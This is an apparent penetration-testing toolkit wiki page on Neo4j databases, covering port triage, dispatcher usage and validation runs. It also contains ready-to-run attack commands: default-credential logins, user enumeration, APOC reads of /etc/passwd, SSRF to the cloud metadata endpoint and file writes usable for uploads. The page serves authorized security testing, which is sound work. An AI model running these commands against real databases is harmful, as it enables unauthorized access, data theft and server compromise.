---
service: neo4j
title: Neo4j
ports: 7474, 7473, 7687
aliases: neo4j-http, bolt
---

# Neo4j — quick wins

**When you see it:** 7474/tcp (HTTP browser) or 7687/tcp (Bolt) open → *candidate* Neo4j.
The dispatcher only touches 7474 (HTTP) and 7687 (raw TCP banner); on 7687 it does **not**
perform the Bolt handshake, so an open 7687 is "maybe Neo4j, maybe something else listening
on the Bolt port". The default `neo4j:neo4j` login is worth trying (the dispatcher's gated
check is HTTP-only on 7474 and tests the legacy `/db/data/` endpoint — it does not probe
Bolt credentials). Neo4j Browser releases **before 4.4** are affected by **CVE-2021-34371**
(JEXL-based RCE in the Browser interface). If the APOC plugin is installed, an authenticated
user can read local files, make outbound HTTP (SSRF), and **write files** via `apoc.export.*`
inside the import directory.

> Authorized testing only. Triage is read-only. Steps marked ✏️ use APOC procedures that read
> files, make outbound requests, **or write files** — get sign-off before using `apoc.load.*`
> or `apoc.export.*`.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-neo4j.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-neo4j.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `7474, 7473, 7687`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_NEO4J_DEFAULT_CRED`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — Neo4j HTTP/Bolt reachability
- **2 / enumeration** — Auth and API checks

### Risk & scope

- Tags: `database`, `graph`.
- Priority base: `700`.
- Next action: Review unauth API and default credential results

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v5 real-network sweep (v0.36.23): **LIVE-REAL-FINDING** against `127.0.0.1:7474` (rc=0) — real neo4j; NEO4J_AUTH=none reproduces the common misconfig

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -s http://H:7474/                                  # browser UI + "neo4j_version" JSON
curl -s http://H:7474/db/data/                          # legacy REST root (unauth?)
curl -ks https://H:7473/                                # HTTPS browser — the dispatcher skips 7473
nc -nv -w 3 H 7687                                      # Bolt reachable — no handshake
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j "CALL dbms.components()"   # default creds + version
```

If `/db/data/` is unauthenticated, read the version from `dbms.components()` or the HTTP
root JSON and pick the right Cypher endpoint for enumeration: `/db/data/cypher` on pre-4.x
releases, `/db/neo4j/tx` on 4.x+. Keep the query bounded (`LIMIT 10`) on the first probe.

## Quick wins

### Default credentials → version + schema
```sh
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j \
  "CALL dbms.components() YIELD name,versions,edition RETURN *"
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j "CALL db.labels(); CALL db.schema.visualization()"
```
*Why:* `neo4j:neo4j` is the install default (first login normally forces a change — many
deployments never do). `dbms.components()` gives the exact version for CVE mapping; labels +
schema map the data.

### List users / roles
```sh
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j "SHOW USERS"
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j "CALL dbms.security.listUsers()"
```
*Why:* enumerates every database account and role — targets for reuse and privilege review.

### APOC local file read / SSRF / sandboxed write ✏️
```sh
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j \
  "CALL apoc.load.json('file:///etc/passwd') YIELD value RETURN value"
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j \
  "CALL apoc.load.json('http://169.254.169.254/latest/meta-data/') YIELD value RETURN value"
# File write inside the import directory (apoc.export.* family):
cypher-shell -a bolt://H:7687 -u neo4j -p neo4j \
  "CALL apoc.export.csv.all('aranum-probe.csv', {})"
```
*Why:* when the APOC plugin is installed (extremely common), `apoc.load.json/csv` reads
server-side files and issues outbound HTTP → arbitrary file read + SSRF to cloud metadata.
`apoc.export.*` writes files inside the Neo4j import directory — pair with a web root
(Tomcat/`static/`) mapped to that path and the write becomes an upload primitive. Marked ✏️
because the export path *does* persist a file.

## aranum helpers
- `aranumtoolkit/network/enum-neo4j.sh` — dispatcher.
  - HTTP API: only on `port == 7474` — fetches `/` for `"neo4j_version"` and `/db/data/` to
    decide the unauth-API finding. **Nothing on 7473** (HTTPS browser) and nothing on other
    HTTP ports.
  - Bolt: only on `port == 7687` — raw TCP connect via `nc`. The dispatcher does **not**
    speak Bolt; an open 7687 means "TCP reachable", not "confirmed Neo4j".
  - Default credential probe: HTTP-only on 7474 against `/db/data/`, gated by
    `ENUM_NEO4J_DEFAULT_CRED=1`. It does **not** test Bolt creds, and failed attempts can
    lock the account if a lockout policy is set.

A `Neo4j DEFAULT CRED (neo4j/neo4j) WORKED` line is the auth success signal — the dispatcher records working credentials specifically when the first-run default password is still in place.


## Gotchas
- Neo4j 4.x+ forces a password change on first `neo4j:neo4j` login — you may authenticate but be required to reset before any query runs; note it as a valid-cred finding.
- `apoc.import.file_use_neo4j_config=true` (default) confines file access to the import dir — file read may be sandboxed; test the actual path.
- 7473 is the HTTPS browser — the dispatcher does not touch it. Probe it manually
  (`curl -ks https://H:7473/`) if the sweep already proves TCP reachability.
- Bolt on 7687 may be TLS-only (`bolt+s://` / `neo4j+s://`), in which case the dispatcher's
  banner read returns no meaningful bytes — treat `nc` silence here as "TLS Bolt, test with
  `cypher-shell -a bolt+s://H:7687`".
- The dispatcher's old warning about Bolt RMI/Java deserialization CVEs was stale; the real
  pre-4.4 concern is **CVE-2021-34371** (Neo4j Browser JEXL RCE) — check `dbms.components()`
  and map the version there.

## Sources
- HackTricks `7474-pentesting-neo4j`; Neo4j APOC procedure docs; Neo4j default-credential/hardening notes.

<!-- rev10:capabilities:start -->
<!-- synced from enum-neo4j.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`curl`, `nc`

### CVEs / KB references

- [CVE-2021-34371](https://nvd.nist.gov/vuln/detail/CVE-2021-34371)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-neo4j.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `neo4j:community`

**Wire-protocol surface:** neo4j:community serves HTTP on 7474/tcp + Bolt on 7687/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.06s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

